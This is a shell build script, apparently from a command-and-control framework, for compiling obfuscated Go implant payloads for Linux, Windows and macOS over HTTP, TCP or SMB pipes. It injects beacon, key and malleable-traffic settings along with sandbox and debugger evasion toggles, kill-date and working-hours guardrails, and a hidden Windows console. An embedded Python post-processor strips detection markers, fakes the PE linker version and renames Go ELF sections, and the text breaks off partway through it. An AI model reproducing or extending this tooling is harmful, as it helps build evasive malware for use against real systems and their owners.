#!/bin/sh
set -e  # Exit on error

# Check for project export mode FIRST
if [ "$EXPORT_PROJECT" = "TRUE" ]; then
    echo "=== Project Export Mode ==="
    echo "OS: ${OS}"
    echo "PAYLOAD_TYPE: ${PAYLOAD_TYPE:-http}"
    echo "PROJECT_ID: ${PROJECT_ID}"
    echo "OUTPUT_FILENAME: ${OUTPUT_FILENAME}"

    # Determine source directory based on OS and payload type
    payload_type=${PAYLOAD_TYPE:-http}
    case "${OS}" in
        "linux")
            if [ "$payload_type" = "tcp" ]; then
                source_dir="TCP_Linux"
            else
                source_dir="Linux"
            fi
            ;;
        "windows")
            if [ "$payload_type" = "smb" ]; then
                source_dir="SMB_Windows"
            elif [ "$payload_type" = "tcp" ]; then
                source_dir="TCP_Windows"
            else
                source_dir="Windows"
            fi
            ;;
        "darwin")
            if [ "$payload_type" = "tcp" ]; then
                source_dir="TCP_Darwin"
            else
                source_dir="Darwin"
            fi
            ;;
        *)
            echo "Error: Unknown OS ${OS}"
            exit 1
            ;;
    esac
    
    # Setup directory for export
    rm -rf /app/*
    mkdir -p /app
    
    # Copy ALL files from the OS-specific directory
    echo "Copying all ${source_dir} files..."
    cp -r /build/${source_dir}/* /app/ 2>/dev/null || true
    
    # Copy the init_variables.go file (underscore prefix ensures init() runs before getEnv.go)
    cp /shared/${PROJECT_ID}_init_variables.go /app/_init_variables.go
    
    # Copy go.mod from preload
    cp /preload/go.mod /app/go.mod
    cp /preload/go.sum /app/go.sum
    
    # Copy build script
    cp /shared/${PROJECT_ID}_build.sh /app/build.sh
    chmod +x /app/build.sh
    
    # Copy Makefile
    if [ -f "/shared/${PROJECT_ID}_Makefile" ]; then
        cp /shared/${PROJECT_ID}_Makefile /app/Makefile
    fi
    
    # For Windows, also copy the batch file
    if [ "${OS}" = "windows" ] && [ -f "/shared/${PROJECT_ID}_build.bat" ]; then
        cp /shared/${PROJECT_ID}_build.bat /app/build.bat
    fi
    
    # Clean up temporary files
    rm -f /shared/${PROJECT_ID}_*
    
    # Zip everything up
    cd /
    zip -r "/shared/${OUTPUT_FILENAME}" app/
    # Make file deletable by other containers (websocket runs as non-root user)
    chmod 666 "/shared/${OUTPUT_FILENAME}"
    chown 1001:1001 "/shared/${OUTPUT_FILENAME}" 2>/dev/null || true

    echo "Project exported to /shared/${OUTPUT_FILENAME}"
    rm -f /shared/${PROJECT_ID}_*

    exit 0
fi

# Function to generate a random module name
generate_random_module_name() {
    head /dev/urandom | tr -dc A-Za-z0-9 | head -c 15
}

# Function to setup the build directory
setup_build_dir() {
    local build_os=$1
    local payload_type=${PAYLOAD_TYPE:-http}
    local source_dir

    case "${build_os}" in
        "linux")
            # Check if this is a TCP payload
            if [ "$payload_type" = "tcp" ]; then
                source_dir="TCP_Linux"
            else
                source_dir="Linux"
            fi
            ;;
        "windows" | "win")
            # Check if this is an SMB or TCP payload
            if [ "$payload_type" = "smb" ]; then
                source_dir="SMB_Windows"
            elif [ "$payload_type" = "tcp" ]; then
                source_dir="TCP_Windows"
            else
                source_dir="Windows"
            fi
            ;;
        "darwin")
            # Check if this is a TCP payload
            if [ "$payload_type" = "tcp" ]; then
                source_dir="TCP_Darwin"
            else
                source_dir="Darwin"
            fi
            ;;
        *)
            echo "Error: Unknown OS ${build_os}"
            exit 1
            ;;
    esac

    echo "=== Setting up build directory for ${build_os} (payload_type: ${payload_type}) ==="
    rm -rf /app/*
    mkdir -p /app

    # Copy everything from the OS-specific directory
    echo "Copying all files from /build/${source_dir}/..."
    cp -r /build/${source_dir}/* /app/ 2>/dev/null || true

    # List what was copied for debugging
    echo "Files copied to /app:"
    ls -la /app/

    echo "Build directory setup complete."
}

# Initialize go.mod with random module name
initialize_go_mod() {
    local module_name=$1
    echo "Initializing go.mod with random module name: ${module_name}"
    cd /app

    # Initialize new module with random name
    go mod init "${module_name}"
    
    # Copy the exact dependencies from preload
    echo "require (" >> go.mod
    awk '/require \(/,/\)/' /preload/go.mod | grep -v "require (" | grep -v ")" >> go.mod
    echo ")" >> go.mod
    
    # Copy the go.sum exactly as is
    cp /preload/go.sum ./go.sum

    echo "Module initialization complete."
}

# Function to replace imports
replace_imports() {
    local new_module_name=$1

    echo "Updating imports to use random module name: ${new_module_name}"
    
    # Update any internal package imports if they exist
    find /app -type f -name '*.go' -exec sed -i "s|\"client/|\"${new_module_name}/|g" '{}' ';'
    
    # If you have other import patterns, add them here
    find /app -type f -name '*.go' -exec sed -i "s|\"payload/|\"${new_module_name}/|g" '{}' ';'
    
    echo "Import replacement complete."
}

# Build binary function
build_binary() {
    local os=$1
    local arch=$2
    local module_name=$3

    echo "Building binary for ${os}/${arch}..."

    # Build feature tags for modular payload builds
    # When FEATURES is set, only selected features are compiled in.
    # When FEATURES is empty/unset, all features are included (backward compatible).
    BUILD_TAGS=""
    if [ -n "${FEATURES}" ]; then
        echo "=== Modular Build Mode ==="
        echo "Selected features: ${FEATURES}"
        tag_list="feature_modular"
        OLD_IFS="$IFS"
        IFS=','
        for feat in ${FEATURES}; do
            feat=$(echo "$feat" | tr -d ' ')
            [ -n "$feat" ] && tag_list="${tag_list},feature_${feat}"
        done
        IFS="$OLD_IFS"
        BUILD_TAGS="-tags ${tag_list}"
        echo "Build tags: ${tag_list}"
        echo "==========================="
    fi

    # Handle dylib format for Darwin (c-shared buildmode)
    BUILDMODE_FLAG=""
    if [ "${FORMAT}" = "dylib" ] && [ "${os}" = "darwin" ]; then
        echo "=== Dylib Build Mode (c-shared) ==="
        if [ -n "${BUILD_TAGS}" ]; then
            BUILD_TAGS=$(echo "${BUILD_TAGS}" | sed 's/-tags //')
            BUILD_TAGS="-tags ${BUILD_TAGS},build_dylib"
        else
            BUILD_TAGS="-tags build_dylib"
        fi
        export CGO_ENABLED=1
        if [ "${arch}" = "arm64" ]; then
            export CC="zig cc -target aarch64-macos"
        else
            export CC="zig cc -target x86_64-macos"
        fi
        BUILDMODE_FLAG="-buildmode=c-shared"
        echo "CC: ${CC}"
        echo "Build tags: ${BUILD_TAGS}"
        echo "==================================="
    fi

    # Display HTTP method configuration
    echo "=== HTTP Method Configuration ==="
    echo "GET method: ${GET_METHOD:-GET}"
    echo "POST method: ${POST_METHOD:-POST}"
    echo "================================="

    # Build toggle flags
    TOGGLE_FLAGS=""
    [ ! -z "${TOGGLE_CHECK_ENVIRONMENT}" ] && TOGGLE_FLAGS="${TOGGLE_FLAGS} -X 'main.toggleCheckEnvironment=${TOGGLE_CHECK_ENVIRONMENT}'"
    [ ! -z "${TOGGLE_CHECK_TIME_DISCREPANCY}" ] && TOGGLE_FLAGS="${TOGGLE_FLAGS} -X 'main.toggleCheckTimeDiscrepancy=${TOGGLE_CHECK_TIME_DISCREPANCY}'"
    [ ! -z "${TOGGLE_CHECK_MEMORY_PATTERNS}" ] && TOGGLE_FLAGS="${TOGGLE_FLAGS} -X 'main.toggleCheckMemoryPatterns=${TOGGLE_CHECK_MEMORY_PATTERNS}'"
    [ ! -z "${TOGGLE_CHECK_PARENT_PROCESS}" ] && TOGGLE_FLAGS="${TOGGLE_FLAGS} -X 'main.toggleCheckParentProcess=${TOGGLE_CHECK_PARENT_PROCESS}'"
    [ ! -z "${TOGGLE_CHECK_LOADED_LIBRARIES}" ] && TOGGLE_FLAGS="${TOGGLE_FLAGS} -X 'main.toggleCheckLoadedLibraries=${TOGGLE_CHECK_LOADED_LIBRARIES}'"
    [ ! -z "${TOGGLE_CHECK_DOCKER_CONTAINER}" ] && TOGGLE_FLAGS="${TOGGLE_FLAGS} -X 'main.toggleCheckDockerContainer=${TOGGLE_CHECK_DOCKER_CONTAINER}'"
    [ ! -z "${TOGGLE_CHECK_PROCESS_LIST}" ] && TOGGLE_FLAGS="${TOGGLE_FLAGS} -X 'main.toggleCheckProcessList=${TOGGLE_CHECK_PROCESS_LIST}'"

    # Build safety check flags
    SAFETY_FLAGS=""
    [ ! -z "${SAFETY_HOSTNAME}" ] && SAFETY_FLAGS="${SAFETY_FLAGS} -X 'main.safetyHostname=${SAFETY_HOSTNAME}'"
    [ ! -z "${SAFETY_USERNAME}" ] && SAFETY_FLAGS="${SAFETY_FLAGS} -X 'main.safetyUsername=${SAFETY_USERNAME}'"
    [ ! -z "${SAFETY_DOMAIN}" ] && SAFETY_FLAGS="${SAFETY_FLAGS} -X 'main.safetyDomain=${SAFETY_DOMAIN}'"
    [ ! -z "${SAFETY_FILE_PATH}" ] && SAFETY_FLAGS="${SAFETY_FLAGS} -X 'main.safetyFilePath=${SAFETY_FILE_PATH}'"
    [ ! -z "${SAFETY_FILE_MUST_EXIST}" ] && SAFETY_FLAGS="${SAFETY_FLAGS} -X 'main.safetyFileMustExist=${SAFETY_FILE_MUST_EXIST}'"
    [ ! -z "${SAFETY_PROCESS}" ] && SAFETY_FLAGS="${SAFETY_FLAGS} -X 'main.safetyProcess=${SAFETY_PROCESS}'"
    [ ! -z "${SAFETY_KILL_DATE}" ] && SAFETY_FLAGS="${SAFETY_FLAGS} -X 'main.safetyKillDate=${SAFETY_KILL_DATE}'"
    [ ! -z "${SAFETY_WORK_HOURS_START}" ] && SAFETY_FLAGS="${SAFETY_FLAGS} -X 'main.safetyWorkHoursStart=${SAFETY_WORK_HOURS_START}'"
    [ ! -z "${SAFETY_WORK_HOURS_END}" ] && SAFETY_FLAGS="${SAFETY_FLAGS} -X 'main.safetyWorkHoursEnd=${SAFETY_WORK_HOURS_END}'"

    # Debug output (optional - remove in production)
    echo "[*] Building payload with safety checks:"
    [ ! -z "${SAFETY_HOSTNAME}" ] && echo "  - Hostname: ${SAFETY_HOSTNAME}"
    [ ! -z "${SAFETY_USERNAME}" ] && echo "  - Username: ${SAFETY_USERNAME}"
    [ ! -z "${SAFETY_DOMAIN}" ] && echo "  - Domain: ${SAFETY_DOMAIN}"
    [ ! -z "${SAFETY_FILE_PATH}" ] && echo "  - File: ${SAFETY_FILE_PATH} (must_exist: ${SAFETY_FILE_MUST_EXIST})"
    [ ! -z "${SAFETY_PROCESS}" ] && echo "  - Process: ${SAFETY_PROCESS}"
    [ ! -z "${SAFETY_KILL_DATE}" ] && echo "  - Kill Date: ${SAFETY_KILL_DATE}"
    [ ! -z "${SAFETY_WORK_HOURS_START}" ] && echo "  - Working Hours: ${SAFETY_WORK_HOURS_START} - ${SAFETY_WORK_HOURS_END}"

    # Build SMB-specific flags if this is an SMB payload
    SMB_FLAGS=""
    if [ "${PAYLOAD_TYPE}" = "smb" ]; then
        if [ -z "${PIPE_NAME}" ]; then
            echo "[ERROR] PIPE_NAME environment variable required for SMB payloads"
            exit 1
        fi
        echo "[*] Building SMB payload with pipe: ${PIPE_NAME}"
        SMB_FLAGS="-X 'main.pipeName=${PIPE_NAME}'"
        # Add SMB transform profile if configured
        if [ ! -z "${SMB_DATA_TRANSFORMS}" ]; then
            echo "[*] SMB data transforms configured"
            SMB_FLAGS="${SMB_FLAGS} -X 'main.smbDataTransforms=${SMB_DATA_TRANSFORMS}'"
        fi
    fi

    # Build TCP-specific flags if this is a TCP payload
    TCP_FLAGS=""
    if [ "${PAYLOAD_TYPE}" = "tcp" ]; then
        echo "[*] Building TCP payload on port: ${TCP_PORT:-4444}"
        TCP_FLAGS="-X 'main.tcpPort=${TCP_PORT:-4444}'"
        # Add encrypted config (contains TCP Port, Secret, Public Key)
        if [ ! -z "${ENCRYPTED_CONFIG}" ]; then
            TCP_FLAGS="${TCP_FLAGS} -X 'main.encryptedConfig=${ENCRYPTED_CONFIG}'"
        fi
        # Add TCP transform profile if configured
        if [ ! -z "${TCP_DATA_TRANSFORMS}" ]; then
            echo "[*] TCP data transforms configured"
            TCP_FLAGS="${TCP_FLAGS} -X 'main.tcpDataTransforms=${TCP_DATA_TRANSFORMS}'"
        fi
    fi

    # Windows GUI subsystem (hides console window)
    WINDOWS_SUBSYSTEM_FLAG=""
    if [ "${os}" = "windows" ]; then
        WINDOWS_SUBSYSTEM_FLAG="-H windowsgui"
    fi

    # Run garble build with all flags including safety checks
    cd /app

    # Generate PE version info resource for Windows (only if operator specified fields)
    if [ "${os}" = "windows" ] && [ -n "${PE_FILE_DESCRIPTION}${PE_COMPANY_NAME}${PE_PRODUCT_NAME}${PE_FILE_VERSION}" ]; then
        cat > /tmp/gen_winres.py << 'PYEOF'
import json, os
d = {"RT_VERSION":{"#1":{"0000":{"fixed":{
    "file_version": os.environ.get("PE_FILE_VERSION", "1.0.0.0"),
    "product_version": os.environ.get("PE_PRODUCT_VERSION", "1.0.0.0")},
    "info":{"0409":{
    "FileDescription": os.environ.get("PE_FILE_DESCRIPTION", ""),
    "FileVersion": os.environ.get("PE_FILE_VERSION", "1.0.0.0"),
    "ProductVersion": os.environ.get("PE_PRODUCT_VERSION", "1.0.0.0"),
    "CompanyName": os.environ.get("PE_COMPANY_NAME", ""),
    "ProductName": os.environ.get("PE_PRODUCT_NAME", "")
}}}}}}
with open("/tmp/winres.json", "w") as f:
    json.dump(d, f)
PYEOF
        python3 /tmp/gen_winres.py
        go-winres make --arch "${arch}" --in /tmp/winres.json --out /app/rsrc 2>&1 && \
            echo "[+] Generated PE version info" || \
            echo "[!] PE version info skipped"
    elif [ "${os}" = "windows" ]; then
        echo "[*] No PE version info requested (default: no resource section)"
    fi

    # Use different ldflags for SMB, TCP, and HTTP payloads
    if [ "${PAYLOAD_TYPE}" = "smb" ]; then
        # SMB payload - uses config key for runtime decryption
        GOOS=${os} GOARCH=${arch} garble -seed=random -literals -tiny -debugdir=none build ${BUILDMODE_FLAG} ${BUILD_TAGS} \
            -ldflags "${WINDOWS_SUBSYSTEM_FLAG} -w -s -buildid= \
            -X 'main.cfgKey=${XOR_KEY}' \
            -X 'main.clientID=${CLIENTID}' \
            -X 'main.sleep=${SLEEP}' \
            -X 'main.jitter=${JITTER}' \
            -X 'main.secret=${SECRET}' \
            -X 'main.encryptedConfig=${ENCRYPTED_CONFIG}' \
            -X 'main.MALLEABLE_LINK_DATA_FIELD=${MALLEABLE_LINK_DATA_FIELD}' \
            -X 'main.MALLEABLE_LINK_COMMANDS_FIELD=${MALLEABLE_LINK_COMMANDS_FIELD}' \
            -X 'main.MALLEABLE_LINK_HANDSHAKE_FIELD=${MALLEABLE_LINK_HANDSHAKE_FIELD}' \
            -X 'main.MALLEABLE_LINK_HANDSHAKE_RESP_FIELD=${MALLEABLE_LINK_HANDSHAKE_RESP_FIELD}' \
            -X 'main.MALLEABLE_LINK_UNLINK_FIELD=${MALLEABLE_LINK_UNLINK_FIELD}' \
            -X 'main.MALLEABLE_ROUTING_ID_FIELD=${MALLEABLE_ROUTING_ID_FIELD}' \
            -X 'main.MALLEABLE_PAYLOAD_FIELD=${MALLEABLE_PAYLOAD_FIELD}' \
            -X 'main.MALLEABLE_MAX_POST_BYTES=${MAX_POST_BYTES}' \
            -X 'main.jfCT=${JF_CT}' \
            -X 'main.jfCO=${JF_CO}' \
            -X 'main.jfCI=${JF_CI}' \
            -X 'main.jfCB=${JF_CB}' \
            -X 'main.jfAI=${JF_AI}' \
            -X 'main.jfFN=${JF_FN}' \
            -X 'main.jfOF=${JF_OF}' \
            -X 'main.jfRP=${JF_RP}' \
            -X 'main.jfCC=${JF_CC}' \
            -X 'main.jfTC=${JF_TC}' \
            -X 'main.jfDA=${JF_DA}' \
            -X 'main.jfAR=${JF_AR}' \
            -X 'main.jfTS=${JF_TS}' \
            -X 'main.jfJI=${JF_JI}' \
            -X 'main.jfOU=${JF_OU}' \
            -X 'main.jfEC=${JF_EC}' \
            -X 'main.jfER=${JF_ER}' \
            -X 'main.jfV=${JF_V}' \
            -X 'main.jfT=${JF_T}' \
            -X 'main.jfTPL=${JF_TPL}' \
            -X 'main.jfP=${JF_P}' \
            -X 'main.jfBD=${JF_BD}' \
            -X 'main.jfCD=${JF_CD}' \
            -X 'main.jfST=${JF_ST}' \
            -X 'main.jfNC=${JF_NC}' \
            -X 'main.jfSI=${JF_SI}' \
            -X 'main.jfSG=${JF_SG}' \
            -X 'main.jfSD=${JF_SD}' \
            -X 'main.jfCT2=${JF_CT2}' \
            -X 'main.jfET=${JF_ET}' \
            -X 'main.jfMD=${JF_MD}' \
            -X 'main.protoTypeHandshake=${PROTO_TYPE_HANDSHAKE}' \
            -X 'main.protoTypeHsResp=${PROTO_TYPE_HS_RESP}' \
            -X 'main.protoTypePing=${PROTO_TYPE_PING}' \
            -X 'main.protoTypePong=${PROTO_TYPE_PONG}' \
            -X 'main.protoTypeData=${PROTO_TYPE_DATA}' \
            -X 'main.protoTypeDisconnect=${PROTO_TYPE_DISCONNECT}' \
            -X 'main.protoTypeLinkHsResp=${PROTO_TYPE_LINK_HS}' \
            -X 'main.protoKeyType=${PROTO_KEY_TYPE}' \
            -X 'main.protoKeyPayload=${PROTO_KEY_PAYLOAD}' \
            -X 'main.protoKeyAgentId=${PROTO_KEY_AGENT_ID}' \
            -X 'main.protoKeyResults=${PROTO_KEY_RESULTS}' \
            -X 'main.protoKeyCommands=${PROTO_KEY_COMMANDS}' \
            -X 'main.protoKeySr=${PROTO_KEY_SR}' \
            -X 'main.protoAuthPrefix=${PROTO_AUTH_PREFIX}' \
            -X 'main.protoAuthOk=${PROTO_AUTH_OK}' \
            -X 'main.protoMetaStartup=${PROTO_META_STARTUP}' \
            -X 'main.protoMetaActive=${PROTO_META_ACTIVE}' \
            ${SMB_FLAGS} \
            ${SAFETY_FLAGS}" \
            -trimpath -o "/output/${OUTPUT_FILENAME}"
    elif [ "${PAYLOAD_TYPE}" = "tcp" ]; then
        # TCP payload - uses config key for runtime decryption
        GOOS=${os} GOARCH=${arch} garble -seed=random -literals -tiny -debugdir=none build ${BUILDMODE_FLAG} ${BUILD_TAGS} \
            -ldflags "${WINDOWS_SUBSYSTEM_FLAG} -w -s -buildid= \
            -X 'main.cfgKey=${XOR_KEY}' \
            -X 'main.clientID=${CLIENTID}' \
            -X 'main.sleep=${SLEEP}' \
            -X 'main.jitter=${JITTER}' \
            -X 'main.secret=${SECRET}' \
            -X 'main.MALLEABLE_LINK_DATA_FIELD=${MALLEABLE_LINK_DATA_FIELD}' \
            -X 'main.MALLEABLE_LINK_COMMANDS_FIELD=${MALLEABLE_LINK_COMMANDS_FIELD}' \
            -X 'main.MALLEABLE_LINK_HANDSHAKE_FIELD=${MALLEABLE_LINK_HANDSHAKE_FIELD}' \
            -X 'main.MALLEABLE_LINK_HANDSHAKE_RESP_FIELD=${MALLEABLE_LINK_HANDSHAKE_RESP_FIELD}' \
            -X 'main.MALLEABLE_LINK_UNLINK_FIELD=${MALLEABLE_LINK_UNLINK_FIELD}' \
            -X 'main.MALLEABLE_ROUTING_ID_FIELD=${MALLEABLE_ROUTING_ID_FIELD}' \
            -X 'main.MALLEABLE_PAYLOAD_FIELD=${MALLEABLE_PAYLOAD_FIELD}' \
            -X 'main.MALLEABLE_MAX_POST_BYTES=${MAX_POST_BYTES}' \
            -X 'main.jfCT=${JF_CT}' \
            -X 'main.jfCO=${JF_CO}' \
            -X 'main.jfCI=${JF_CI}' \
            -X 'main.jfCB=${JF_CB}' \
            -X 'main.jfAI=${JF_AI}' \
            -X 'main.jfFN=${JF_FN}' \
            -X 'main.jfOF=${JF_OF}' \
            -X 'main.jfRP=${JF_RP}' \
            -X 'main.jfCC=${JF_CC}' \
            -X 'main.jfTC=${JF_TC}' \
            -X 'main.jfDA=${JF_DA}' \
            -X 'main.jfAR=${JF_AR}' \
            -X 'main.jfTS=${JF_TS}' \
            -X 'main.jfJI=${JF_JI}' \
            -X 'main.jfOU=${JF_OU}' \
            -X 'main.jfEC=${JF_EC}' \
            -X 'main.jfER=${JF_ER}' \
            -X 'main.jfV=${JF_V}' \
            -X 'main.jfT=${JF_T}' \
            -X 'main.jfTPL=${JF_TPL}' \
            -X 'main.jfP=${JF_P}' \
            -X 'main.jfBD=${JF_BD}' \
            -X 'main.jfCD=${JF_CD}' \
            -X 'main.jfST=${JF_ST}' \
            -X 'main.jfNC=${JF_NC}' \
            -X 'main.jfSI=${JF_SI}' \
            -X 'main.jfSG=${JF_SG}' \
            -X 'main.jfSD=${JF_SD}' \
            -X 'main.jfCT2=${JF_CT2}' \
            -X 'main.jfET=${JF_ET}' \
            -X 'main.jfMD=${JF_MD}' \
            -X 'main.protoTypeHandshake=${PROTO_TYPE_HANDSHAKE}' \
            -X 'main.protoTypeHsResp=${PROTO_TYPE_HS_RESP}' \
            -X 'main.protoTypePing=${PROTO_TYPE_PING}' \
            -X 'main.protoTypePong=${PROTO_TYPE_PONG}' \
            -X 'main.protoTypeData=${PROTO_TYPE_DATA}' \
            -X 'main.protoTypeDisconnect=${PROTO_TYPE_DISCONNECT}' \
            -X 'main.protoTypeLinkHsResp=${PROTO_TYPE_LINK_HS}' \
            -X 'main.protoKeyType=${PROTO_KEY_TYPE}' \
            -X 'main.protoKeyPayload=${PROTO_KEY_PAYLOAD}' \
            -X 'main.protoKeyAgentId=${PROTO_KEY_AGENT_ID}' \
            -X 'main.protoKeyResults=${PROTO_KEY_RESULTS}' \
            -X 'main.protoKeyCommands=${PROTO_KEY_COMMANDS}' \
            -X 'main.protoKeySr=${PROTO_KEY_SR}' \
            -X 'main.protoAuthPrefix=${PROTO_AUTH_PREFIX}' \
            -X 'main.protoAuthOk=${PROTO_AUTH_OK}' \
            -X 'main.protoMetaStartup=${PROTO_META_STARTUP}' \
            -X 'main.protoMetaActive=${PROTO_META_ACTIVE}' \
            ${TCP_FLAGS} \
            ${SAFETY_FLAGS}" \
            -trimpath -o "/output/${OUTPUT_FILENAME}"
    else
        # HTTP payload - full ldflags
        GOOS=${os} GOARCH=${arch} garble -seed=random -literals -tiny build ${BUILDMODE_FLAG} ${BUILD_TAGS} \
            -ldflags "${WINDOWS_SUBSYSTEM_FLAG} -w -s -buildid= \
            -X 'main.cfgKey=${XOR_KEY}' \
            -X 'main.clientID=${CLIENTID}' \
            -X 'main.sleep=${SLEEP}' \
            -X 'main.jitter=${JITTER}' \
            -X 'main.userAgent=${USER_AGENT}' \
            -X 'main.contentType=${CONTENT_TYPE}' \
            -X 'main.customHeaders=${CUSTOM_HEADERS}' \
            -X 'main.getRoute=${GET_ROUTE}' \
            -X 'main.postRoute=${POST_ROUTE}' \
            -X 'main.getMethod=${GET_METHOD}' \
            -X 'main.postMethod=${POST_METHOD}' \
            -X 'main.getClientIDName=${GET_CLIENT_ID_NAME}' \
            -X 'main.getClientIDFormat=${GET_CLIENT_ID_FORMAT}' \
            -X 'main.postClientIDName=${POST_CLIENT_ID_NAME}' \
            -X 'main.postClientIDFormat=${POST_CLIENT_ID_FORMAT}' \
            -X 'main.postSecretName=${POST_SECRET_NAME}' \
            -X 'main.postSecretFormat=${POST_SECRET_FORMAT}' \
            -X 'main.publicKey=${PUBLIC_KEY}' \
            -X 'main.secret=${SECRET}' \
            -X 'main.protocol=${PROTOCOL}' \
            -X 'main.ip=${IP}' \
            -X 'main.port=${PORT}' \
            -X 'main.MALLEABLE_REKEY_COMMAND=${MALLEABLE_REKEY_COMMAND}' \
            -X 'main.MALLEABLE_REKEY_STATUS_FIELD=${MALLEABLE_REKEY_STATUS_FIELD}' \
            -X 'main.MALLEABLE_REKEY_DATA_FIELD=${MALLEABLE_REKEY_DATA_FIELD}' \
            -X 'main.MALLEABLE_REKEY_ID_FIELD=${MALLEABLE_REKEY_ID_FIELD}' \
            -X 'main.MALLEABLE_LINK_DATA_FIELD=${MALLEABLE_LINK_DATA_FIELD}' \
            -X 'main.MALLEABLE_LINK_COMMANDS_FIELD=${MALLEABLE_LINK_COMMANDS_FIELD}' \
            -X 'main.MALLEABLE_LINK_HANDSHAKE_FIELD=${MALLEABLE_LINK_HANDSHAKE_FIELD}' \
            -X 'main.MALLEABLE_LINK_HANDSHAKE_RESP_FIELD=${MALLEABLE_LINK_HANDSHAKE_RESP_FIELD}' \
            -X 'main.MALLEABLE_LINK_UNLINK_FIELD=${MALLEABLE_LINK_UNLINK_FIELD}' \
            -X 'main.MALLEABLE_ROUTING_ID_FIELD=${MALLEABLE_ROUTING_ID_FIELD}' \
            -X 'main.MALLEABLE_PAYLOAD_FIELD=${MALLEABLE_PAYLOAD_FIELD}' \
            -X 'main.MALLEABLE_MAX_POST_BYTES=${MAX_POST_BYTES}' \
            -X 'main.getClientIDTransforms=${GET_CLIENTID_TRANSFORMS}' \
            -X 'main.postClientIDTransforms=${POST_CLIENTID_TRANSFORMS}' \
            -X 'main.postDataTransforms=${POST_DATA_TRANSFORMS}' \
            -X 'main.responseDataTransforms=${RESPONSE_DATA_TRANSFORMS}' \
            -X 'main.geMethodGet=${GE_METHOD_GET}' \
            -X 'main.geMethodPost=${GE_METHOD_POST}' \
            -X 'main.geProtoHttps=${GE_PROTO_HTTPS}' \
            -X 'main.geProtoHttp=${GE_PROTO_HTTP}' \
            -X 'main.gePort443=${GE_PORT_443}' \
            -X 'main.gePort80=${GE_PORT_80}' \
            -X 'main.geFmtUrlNoPort=${GE_FMT_URL_NO_PORT}' \
            -X 'main.geFmtUrlWithPort=${GE_FMT_URL_WITH_PORT}' \
            -X 'main.geFmtUrlQuery=${GE_FMT_URL_QUERY}' \
            -X 'main.geSlash=${GE_SLASH}' \
            -X 'main.httpHeaderUserAgent=${HTTP_HEADER_USER_AGENT}' \
            -X 'main.httpHeaderContentType=${HTTP_HEADER_CONTENT_TYPE}' \
            -X 'main.httpHeaderPadPre=${HTTP_HEADER_PAD_PRE}' \
            -X 'main.httpHeaderPadApp=${HTTP_HEADER_PAD_APP}' \
            -X 'main.httpMetaId=${HTTP_META_ID}' \
            -X 'main.httpMetaEncryption=${HTTP_META_ENCRYPTION}' \
            -X 'main.httpEncRsaAes=${HTTP_ENC_RSA_AES}' \
            -X 'main.jfCT=${JF_CT}' \
            -X 'main.jfCO=${JF_CO}' \
            -X 'main.jfCI=${JF_CI}' \
            -X 'main.jfCB=${JF_CB}' \
            -X 'main.jfAI=${JF_AI}' \
            -X 'main.jfFN=${JF_FN}' \
            -X 'main.jfOF=${JF_OF}' \
            -X 'main.jfRP=${JF_RP}' \
            -X 'main.jfCC=${JF_CC}' \
            -X 'main.jfTC=${JF_TC}' \
            -X 'main.jfDA=${JF_DA}' \
            -X 'main.jfAR=${JF_AR}' \
            -X 'main.jfTS=${JF_TS}' \
            -X 'main.jfJI=${JF_JI}' \
            -X 'main.jfOU=${JF_OU}' \
            -X 'main.jfEC=${JF_EC}' \
            -X 'main.jfER=${JF_ER}' \
            -X 'main.jfV=${JF_V}' \
            -X 'main.jfT=${JF_T}' \
            -X 'main.jfTPL=${JF_TPL}' \
            -X 'main.jfP=${JF_P}' \
            -X 'main.jfBD=${JF_BD}' \
            -X 'main.jfCD=${JF_CD}' \
            -X 'main.jfST=${JF_ST}' \
            -X 'main.jfNC=${JF_NC}' \
            -X 'main.jfSI=${JF_SI}' \
            -X 'main.jfSG=${JF_SG}' \
            -X 'main.jfSD=${JF_SD}' \
            -X 'main.jfCT2=${JF_CT2}' \
            -X 'main.jfET=${JF_ET}' \
            -X 'main.jfMD=${JF_MD}' \
            ${TOGGLE_FLAGS} \
            ${SAFETY_FLAGS}" \
            -trimpath -o "/output/${OUTPUT_FILENAME}"
    fi

    if [ ! -f "/output/${OUTPUT_FILENAME}" ]; then
        echo "Error: Binary build failed for ${os}/${arch}"
        exit 1
    fi

    echo "Binary successfully built: /output/${OUTPUT_FILENAME}"

    # Clean up c-shared header file if present (dylib builds generate one)
    HEADER_FILE="/output/$(echo ${OUTPUT_FILENAME} | sed 's/\.[^.]*$//').h"
    [ -f "${HEADER_FILE}" ] && rm -f "${HEADER_FILE}"

    # Post-build processing to strip IOC markers
    echo "[*] Running post-build processing..."

    # NOTE: objcopy --remove-section corrupts Go static binaries
    # All ELF modifications done in-place via Python postprocess below

    # All platforms: patch binary-level markers
    cat > /tmp/postprocess.py << 'PYEOF'
import sys, struct

def main():
    filename = sys.argv[1]
    os_type = sys.argv[2]

    with open(filename, 'r+b') as f:
        data = bytearray(f.read())
        modified = False

        # Zero Go buildinf magic marker
        marker = b'\xff Go buildinf:'
        idx = data.find(marker)
        while idx != -1:
            for i in range(len(marker)):
                data[idx + i] = 0x00
            modified = True
            idx = data.find(marker, idx + len(marker))

        # Zero go:fipsinfo marker
        fips = b'go:fipsinfo'
        idx = data.find(fips)
        while idx != -1:
            for i in range(len(fips)):
                data[idx + i] = 0x00
            modified = True
            idx = data.find(fips, idx + len(fips))

        # Windows: patch PE linker version (Go 3.0 -> MSVC 14.16)
        if os_type == 'windows' and data[:2] == b'MZ':
            pe_offset = struct.unpack_from('<I', data, 0x3C)[0]
            if pe_offset < len(data) - 4 and data[pe_offset:pe_offset+4] == b'PE\x00\x00':
                opt_offset = pe_offset + 24
                if opt_offset + 4 <= len(data):
                    major = data[opt_offset + 2]
                    minor = data[opt_offset + 3]
                    if major == 3 and minor == 0:
                        data[opt_offset + 2] = 14
                        data[opt_offset + 3] = 16
                        modified = True

        # Linux: rename Go-specific ELF section names and zero section contents
        if os_type == 'linux' and data[:4] == b'\x7fELF':
            ei_class = data[4]
            if ei_class == 2:
                e_shoff = struct.unpack_from('<Q', data, 40)[0]
                e_shentsize = struct.unpack_from('<H', data, 58)[0]
                e_shnum = struct.unpack_from('<H', data, 60)[0]
                e_shstrndx = struct.unpack_from('<H', data, 62)[0]

                shstr_hdr = e_shoff + e_shstrndx * e_shentsize
                shstr_off = struct.unpack_from('<Q', data, shstr_hdr + 24)[0]
                shstr_sz = struct.unpack_from('<Q', data, shstr_hdr + 32)[0]

                renames = {
                    b'.gopclntab': b'.rodata1',
                    b'.typelink': b'.tpdata',
                    b'.itablink': b'.itdata',
                    b'.go.buildinfo': b'.bldmeta',
                    b'.go.fipsinfo': b'.certdata',
                    b'.go.module': b'.moddata',
